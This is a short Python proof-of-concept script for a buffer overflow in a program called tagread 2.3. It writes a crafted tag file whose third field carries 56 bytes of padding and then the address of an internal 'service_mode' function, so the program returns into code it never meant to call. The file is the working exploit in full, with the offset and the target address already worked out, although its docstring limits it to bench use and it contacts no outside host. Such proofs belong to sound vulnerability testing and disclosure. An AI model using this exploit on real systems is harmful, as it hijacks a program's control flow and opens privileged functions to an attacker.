#!/usr/bin/env python3
"""Proof for the overflow in tagread 2.3: a label that ends in a function
nobody called. It runs no code of its own. Use it on the bench only.
  ./poc.py SCAN"""
import sys

from label import scan

TO_RETURN = 56                  # from the start of dest, measured in 31.4
SERVICE_MODE = 0x401b05         # nm bin/tagread | grep service_mode

dest = b"A" * TO_RETURN + SERVICE_MODE.to_bytes(8, "little")
open(sys.argv[1], "wb").write(
    scan([(1, b"CVL-POC001"), (2, b"\x03"), (3, dest)]))
